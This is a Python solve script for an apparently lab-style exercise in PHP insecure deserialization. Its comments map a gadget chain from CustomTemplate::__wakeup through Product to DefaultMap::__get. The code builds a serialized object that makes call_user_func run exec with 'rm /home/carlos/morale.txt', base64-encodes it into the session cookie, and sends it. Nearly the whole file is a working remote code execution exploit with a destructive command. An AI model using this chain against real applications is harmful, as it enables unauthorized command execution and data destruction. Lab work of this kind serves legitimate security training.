import sys
import os
import base64
from urllib.parse import quote
sys.path.insert(0, os.path.join(os.path.dirname(__file__), "../.."))
from utils.base import LabSession

lab = LabSession()

# Source code at /cgi-bin/libs/CustomTemplate.php~ reveals four classes:
#
# CustomTemplate::__wakeup() -> build_product()
# build_product() -> new Product($default_desc_type, $desc)
# Product::__construct($default_desc_type, $desc) -> $this->desc = $desc->$default_desc_type
#   (accessing property named by $default_desc_type triggers __get if $desc is a DefaultMap)
# DefaultMap::__get($name) -> call_user_func($this->callback, $name)
#
# Chain: set DefaultMap->callback = "exec"
#        set CustomTemplate->default_desc_type = "rm /home/carlos/morale.txt"
#
# When deserialized: exec("rm /home/carlos/morale.txt") fires inside Product::__construct.

null = "\x00"
cmd  = "rm /home/carlos/morale.txt"

# PHP private fields serialize as: NUL + ClassName + NUL + fieldName
k_desc_type = f"{null}CustomTemplate{null}default_desc_type"  # 1+14+1+17 = 33
k_desc      = f"{null}CustomTemplate{null}desc"                # 1+14+1+4  = 20
k_callback  = f"{null}DefaultMap{null}callback"                # 1+10+1+8  = 20

payload = (
    f'O:14:"CustomTemplate":2:{{'
    f's:{len(k_desc_type)}:"{k_desc_type}";'
    f's:{len(cmd)}:"{cmd}";'
    f's:{len(k_desc)}:"{k_desc}";'
    f'O:10:"DefaultMap":1:{{'
    f's:{len(k_callback)}:"{k_callback}";'
    f's:4:"exec";'
    f'}}'
    f'}}'
)

cookie = quote(base64.b64encode(payload.encode("latin-1")).decode())

lab.info(f"Sending PHP gadget chain (exec callback, cmd={cmd!r})...")
lab.get("/", cookies={"session": cookie})  # 500 expected; exec fires before error

lab.check_solved()
